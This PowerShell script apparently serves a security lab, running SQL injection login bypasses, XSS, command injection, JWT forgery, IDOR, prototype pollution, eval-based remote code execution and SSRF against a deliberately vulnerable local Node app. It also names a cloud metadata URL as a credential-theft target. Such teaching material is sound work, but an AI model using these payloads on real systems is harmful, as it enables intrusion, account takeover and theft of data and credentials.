# test-vulnerabilities.ps1
# ================================================================
# PowerShell script to demonstrate each OWASP vulnerability in
# vulnerable-app.js
#
# STEP 1 - Start the server in a separate terminal:
#   node vulnerable-app.js
#
# STEP 2 - Run this script:
#   .\test-vulnerabilities.ps1
# ================================================================

$BASE = "http://localhost:3000"

# Helper - print a section header
function Show-Header($title) {
    Write-Host ""
    Write-Host ("=" * 60) -ForegroundColor Cyan
    Write-Host "  $title" -ForegroundColor Yellow
    Write-Host ("=" * 60) -ForegroundColor Cyan
}

# Helper - send a request and print status + body
# -UseBasicParsing suppresses the IE/script execution warning
function Invoke-Demo {
    param($method, $uri, $body = $null, $headers = @{}, $ct = "application/json")
    try {
        $params = @{
            Method           = $method
            Uri              = $uri
            Headers          = $headers
            UseBasicParsing  = $true
            ErrorAction      = "Stop"
        }
        if ($body) {
            $params["Body"]        = $body
            $params["ContentType"] = $ct
        }
        $r = Invoke-WebRequest @params
        Write-Host ("  Status : " + $r.StatusCode) -ForegroundColor Green
        Write-Host ("  Body   : " + $r.Content)    -ForegroundColor White
    }
    catch {
        if ($_.Exception.Response) {
            $code = $_.Exception.Response.StatusCode.value__
        } else {
            $code = "No response (server down or connection refused)"
        }
        Write-Host ("  Status : " + $code)                -ForegroundColor Red
        Write-Host ("  Error  : " + $_.Exception.Message) -ForegroundColor Red
    }
}

# ================================================================
# SETUP - Register a NEW user 'charlie'
# (alice / admin / bob are already seeded -- registering them
#  again would hit a UNIQUE constraint and return 500)
# ================================================================
Show-Header "SETUP -- Register new user charlie"
$regBody = @{ username = "charlie"; password = "charlie789"; email = "charlie@example.com" } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/register" -body $regBody

# ================================================================
# V-02 | A03 - SQL INJECTION (Login endpoint)
# ================================================================
Show-Header "V-02 | SQL INJECTION -- bypass login without a real password"

Write-Host ""
Write-Host "  [+] Normal login (alice / pass123):" -ForegroundColor Magenta
$normalLogin = @{ username = "alice"; password = "pass123" } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/login" -body $normalLogin

Write-Host ""
Write-Host "  [!] Injection payload: admin'--" -ForegroundColor Magenta
Write-Host "  Resulting SQL: WHERE username='admin'--' AND password='...'" -ForegroundColor DarkGray
Write-Host "  Effect: -- comments out the password check, logs in as admin with ANY password" -ForegroundColor DarkGray
$sqlInjBody = @{ username = "admin'--"; password = "wrongpassword" } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/login" -body $sqlInjBody

Write-Host ""
Write-Host "  [!] Second payload: ' OR 1=1 LIMIT 1--" -ForegroundColor Magenta
Write-Host "  Resulting SQL: WHERE username='' OR 1=1 LIMIT 1--' AND password='...'" -ForegroundColor DarkGray
Write-Host "  Effect: 1=1 always true, LIMIT 1 returns first row (admin)" -ForegroundColor DarkGray
$sqlInjBody2 = @{ username = "' OR 1=1 LIMIT 1--"; password = "wrongpassword" } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/login" -body $sqlInjBody2

# ================================================================
# Obtain a real token for the remaining tests (login as alice)
# ================================================================
$TOKEN = $null
try {
    $loginBody = @{ username = "alice"; password = "pass123" } | ConvertTo-Json -Compress
    $lr = Invoke-WebRequest -Method POST -Uri "$BASE/login" `
          -Body $loginBody -ContentType "application/json" `
          -UseBasicParsing -ErrorAction Stop
    $TOKEN = ($lr.Content | ConvertFrom-Json).token
    Write-Host ""
    Write-Host "  [Auth token obtained for alice]" -ForegroundColor DarkGray
}
catch {
    Write-Host ""
    Write-Host "  [ERROR: Could not obtain token -- is node vulnerable-app.js running?]" -ForegroundColor Red
    exit 1
}

$AUTH = @{ Authorization = "Bearer $TOKEN" }

# ================================================================
# V-03 | A03 - CROSS-SITE SCRIPTING (XSS)
# ================================================================
Show-Header "V-03 | XSS -- script tag reflected in HTML response"

Write-Host ""
Write-Host "  [!] Posting comment: <script>alert(document.cookie)</script>" -ForegroundColor Magenta
$xssBody = @{ comment = "<script>alert('XSS: ' + document.cookie)</script>" } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/comments" -body $xssBody -headers $AUTH

Write-Host ""
Write-Host "  >>> Open the response in a browser to see the script execute." -ForegroundColor Yellow

# ================================================================
# V-04 | A01 - IDOR (Missing Authorization)
# ================================================================
Show-Header "V-04 | IDOR -- read other users while logged in as alice (id=2)"

Write-Host ""
Write-Host "  [!] Iterating user IDs 1-4 -- all exposed to alice:" -ForegroundColor Magenta
foreach ($id in 1..4) {
    Write-Host ""
    Write-Host ("  GET /users/" + $id) -ForegroundColor DarkGray
    Invoke-Demo -method GET -uri "$BASE/users/$id" -headers $AUTH
}

# ================================================================
# V-02 | A03 - SQL INJECTION (Search endpoint)
# ================================================================
Show-Header "V-02 | SQL INJECTION -- dump ALL users via search endpoint"

Write-Host ""
Write-Host "  [!] Payload: ?id=1 OR 1=1" -ForegroundColor Magenta
Write-Host "  Resulting SQL: SELECT * FROM users WHERE id=1 OR 1=1" -ForegroundColor DarkGray
Write-Host "  Effect: 1=1 is always true -- returns every row in the table" -ForegroundColor DarkGray
# Space=%20  '='=%3D  so "1 OR 1=1" becomes "1%20OR%201%3D1"
$searchUri = "$BASE/users?id=1%20OR%201%3D1"
Invoke-Demo -method GET -uri $searchUri -headers $AUTH

# ================================================================
# V-08 | A03 - COMMAND INJECTION
# ================================================================
Show-Header "V-08 | COMMAND INJECTION -- execute OS commands via /ping"

Write-Host ""
Write-Host "  [!] Payload: 127.0.0.1 & whoami" -ForegroundColor Magenta
Write-Host "  Shell sees: ping -n 1 127.0.0.1 & whoami" -ForegroundColor DarkGray
# Space=%20  &=%26
$cmdUri1 = "$BASE/ping?ip=127.0.0.1%20%26%20whoami"
Invoke-Demo -method GET -uri $cmdUri1 -headers $AUTH

Write-Host ""
Write-Host "  [!] Payload: 127.0.0.1 & net user" -ForegroundColor Magenta
Write-Host "  Shell sees: ping -n 1 127.0.0.1 & net user" -ForegroundColor DarkGray
$cmdUri2 = "$BASE/ping?ip=127.0.0.1%20%26%20net%20user"
Invoke-Demo -method GET -uri $cmdUri2 -headers $AUTH

# ================================================================
# V-07 | A02 - HARDCODED JWT SECRET -- forge an admin token
# ================================================================
Show-Header "V-07 | HARDCODED JWT SECRET -- forge admin token offline"

Write-Host ""
Write-Host "  [i] JWT secret is '123456' (hardcoded in vulnerable-app.js)." -ForegroundColor Magenta
Write-Host "  [!] Forging an admin token using the known secret..." -ForegroundColor Magenta

$forgedToken = node -e "const j=require('jsonwebtoken'); console.log(j.sign({userId:1,role:'admin'},'123456'));"
Write-Host ("  Forged token: " + $forgedToken.Substring(0, 40) + "...") -ForegroundColor Red

Write-Host ""
Write-Host "  [!] Using forged token to read admin profile (GET /users/1):" -ForegroundColor Magenta
$forgedAuth = @{ Authorization = "Bearer $forgedToken" }
Invoke-Demo -method GET -uri "$BASE/users/1" -headers $forgedAuth

# ================================================================
# V-05 | A02 - WEAK PASSWORD HASHING (MD5)
# ================================================================
Show-Header "V-05 | WEAK HASHING -- reverse MD5 of pass123 instantly"

Write-Host ""
$md5 = [System.BitConverter]::ToString(
    [System.Security.Cryptography.MD5]::Create().ComputeHash(
        [System.Text.Encoding]::UTF8.GetBytes("pass123")
    )
).Replace("-", "").ToLower()

Write-Host ("  MD5('pass123') = " + $md5) -ForegroundColor White
Write-Host "  Paste that hash at crackstation.net -- the password appears in under 1 second." -ForegroundColor DarkGray

# ================================================================
# V-09 | A05 - MISSING SECURITY HEADERS
# ================================================================
Show-Header "V-09 | MISSING SECURITY HEADERS"

Write-Host ""
try {
    $resp = Invoke-WebRequest -Method GET -Uri "$BASE/users/1" `
            -Headers $AUTH -UseBasicParsing -ErrorAction Stop
    $checks = @(
        "Content-Security-Policy",
        "X-Frame-Options",
        "X-Content-Type-Options",
        "Strict-Transport-Security",
        "Referrer-Policy"
    )
    foreach ($h in $checks) {
        if ($resp.Headers.ContainsKey($h)) {
            Write-Host ("  [PRESENT] " + $h + " : " + $resp.Headers[$h]) -ForegroundColor Green
        }
        else {
            Write-Host ("  [MISSING] " + $h) -ForegroundColor Red
        }
    }
}
catch {
    Write-Host "  Could not reach server." -ForegroundColor Red
}

# ================================================================
# V-10 | A09 - SENSITIVE INFORMATION IN LOGS
# ================================================================
Show-Header "V-10 | SENSITIVE LOGS -- check your server terminal"

Write-Host ""
Write-Host "  [i] Switch to the terminal running 'node vulnerable-app.js'." -ForegroundColor Magenta
Write-Host "  You will see output like:" -ForegroundColor DarkGray
Write-Host ""
Write-Host "    [V-10] Register attempt -- password: charlie789" -ForegroundColor White
Write-Host "    [V-10] Hash stored in DB: <md5 hash>" -ForegroundColor White
Write-Host "    [V-10] JWT issued: eyJhbGciOiJIUzI1NiIsInR5cCI6..." -ForegroundColor White
Write-Host ""
Write-Host "  Plaintext passwords and live JWT tokens appear in plaintext logs." -ForegroundColor DarkGray

# ================================================================
# V-06 | A07 - MISSING RATE LIMITING
# ================================================================
Show-Header "V-06 | MISSING RATE LIMITING -- 20 rapid login attempts"

Write-Host ""
Write-Host "  [!] Sending 20 back-to-back failed logins -- no throttle applied:" -ForegroundColor Magenta
$blocked = 0
$allowed = 0
for ($i = 1; $i -le 20; $i++) {
    try {
        $b = @{ username = "alice"; password = "wrongpassword$i" } | ConvertTo-Json -Compress
        Invoke-WebRequest -Method POST -Uri "$BASE/login" `
            -Body $b -ContentType "application/json" `
            -UseBasicParsing -ErrorAction Stop | Out-Null
        $allowed++
    }
    catch { $blocked++ }
}
Write-Host ("  20 attempts sent:  " + $allowed + " went through (should be 0 after 5)") -ForegroundColor White
Write-Host ("  Blocked by server: " + $blocked + " (a hardened app would block all after 5)") -ForegroundColor DarkGray

# ================================================================
# V-11 | A04 - INSECURE DESIGN (No Business Logic Validation)
# ================================================================
Show-Header "V-11 | A04 INSECURE DESIGN -- negative transfer steals money"

Write-Host ""
Write-Host "  [i] First, show alice current balance (should be 1000):" -ForegroundColor Magenta
Invoke-Demo -method GET -uri "$BASE/users/2" -headers $AUTH

Write-Host ""
Write-Host "  [!] Transfer amount=-500 from alice to admin:" -ForegroundColor Magenta
Write-Host "  Effect: alice GAINS 500, admin LOSES 500 (logic inverted)" -ForegroundColor DarkGray
$transferBody = @{ toUserId = 1; amount = -500 } | ConvertTo-Json -Compress
Invoke-Demo -method POST -uri "$BASE/transfer" -body $transferBody -headers $AUTH

Write-Host ""
Write-Host "  [i] Alice balance after negative transfer (should now be 1500):" -ForegroundColor Magenta
Invoke-Demo -method GET -uri "$BASE/users/2" -headers $AUTH

# ================================================================
# V-12 | A06 - VULNERABLE COMPONENTS (lodash prototype pollution)
# ================================================================
Show-Header "V-12 | A06 VULNERABLE COMPONENTS -- lodash prototype pollution"

Write-Host ""
Write-Host "  [i] Installed: lodash v4.17.4 (CVE-2019-10744 - Critical)" -ForegroundColor Magenta
Write-Host "  [i] Run 'npm audit' in the project folder to see all CVEs." -ForegroundColor DarkGray

Write-Host ""
Write-Host "  [!] Sending prototype pollution payload via _.merge():" -ForegroundColor Magenta
Write-Host "  Payload: { '__proto__': { 'isAdmin': true } }" -ForegroundColor DarkGray
Write-Host "  Effect: every plain {} in the Node process inherits isAdmin=true" -ForegroundColor DarkGray

# __proto__ key triggers prototype pollution in lodash _.merge()
$pollutionBody = '{"__proto__":{"isAdmin":true}}'
Invoke-Demo -method POST -uri "$BASE/merge" -body $pollutionBody -headers $AUTH

Write-Host ""
Write-Host "  >>> If probe_isAdmin is true in the response, pollution succeeded." -ForegroundColor Yellow

# ================================================================
# V-13 | A08 - SOFTWARE & DATA INTEGRITY (eval RCE)
# ================================================================
Show-Header "V-13 | A08 SOFTWARE INTEGRITY -- eval() executes arbitrary JS"

Write-Host ""
Write-Host "  [+] Benign expression (2 + 2):" -ForegroundColor Magenta
Invoke-Demo -method GET -uri "$BASE/calculate?expr=2%2B2" -headers $AUTH

Write-Host ""
Write-Host "  [!] RCE payload -- read current working directory:" -ForegroundColor Magenta
Write-Host "  Payload: require('process').cwd()" -ForegroundColor DarkGray
# URL-encode the payload: require('process').cwd()
$rceCwd = "$BASE/calculate?expr=require('process').cwd()"
Invoke-Demo -method GET -uri $rceCwd -headers $AUTH

Write-Host ""
Write-Host "  [!] RCE payload -- list files in current directory:" -ForegroundColor Magenta
Write-Host "  Payload: require('fs').readdirSync('.').join(',')" -ForegroundColor DarkGray
$rceDir = "$BASE/calculate?expr=require('fs').readdirSync('.').join(',')"
Invoke-Demo -method GET -uri $rceDir -headers $AUTH

Write-Host ""
Write-Host "  [!] RCE payload -- run OS command (whoami):" -ForegroundColor Magenta
Write-Host "  Payload: require('child_process').execSync('whoami').toString()" -ForegroundColor DarkGray
$rceCmd = "$BASE/calculate?expr=require('child_process').execSync('whoami').toString()"
Invoke-Demo -method GET -uri $rceCmd -headers $AUTH

# ================================================================
# V-14 | A10 - SSRF (Server-Side Request Forgery)
# ================================================================
Show-Header "V-14 | A10 SSRF -- server fetches any URL you supply"

Write-Host ""
Write-Host "  [+] SSRF probe 1 -- server fetches its own home page (no auth needed):" -ForegroundColor Magenta
Write-Host "  The web server makes an internal HTTP request to itself on 127.0.0.1" -ForegroundColor DarkGray
Write-Host "  Attacker can use this to reach services only bound to loopback." -ForegroundColor DarkGray
$ssrfHome = "$BASE/fetch?url=http://127.0.0.1:3000/"
Invoke-Demo -method GET -uri $ssrfHome -headers $AUTH

Write-Host ""
Write-Host "  [!] SSRF probe 2 -- attempt to reach a common internal admin port:" -ForegroundColor Magenta
Write-Host "  Payload: http://127.0.0.1:8080/ (typical internal metrics/admin port)" -ForegroundColor DarkGray
Write-Host "  Even a 'connection refused' confirms port 8080 is closed (port scanner!)" -ForegroundColor DarkGray
$ssrfPort = "$BASE/fetch?url=http://127.0.0.1:8080/"
Invoke-Demo -method GET -uri $ssrfPort -headers $AUTH

Write-Host ""
Write-Host "  [!] On AWS/Azure/GCP this URL leaks IAM credentials:" -ForegroundColor Magenta
Write-Host "      GET /fetch?url=http://169.254.169.254/latest/meta-data/" -ForegroundColor White
Write-Host "  (Not executed here -- would expose cloud credentials on a real server)" -ForegroundColor DarkGray

# ================================================================
# DONE
# ================================================================
Write-Host ""
Write-Host ("=" * 60) -ForegroundColor Cyan
Write-Host "  All 14 findings across all 10 OWASP categories complete." -ForegroundColor Green
Write-Host "  Check server terminal for V-10 log evidence." -ForegroundColor Green
Write-Host ("=" * 60) -ForegroundColor Cyan
Write-Host ""
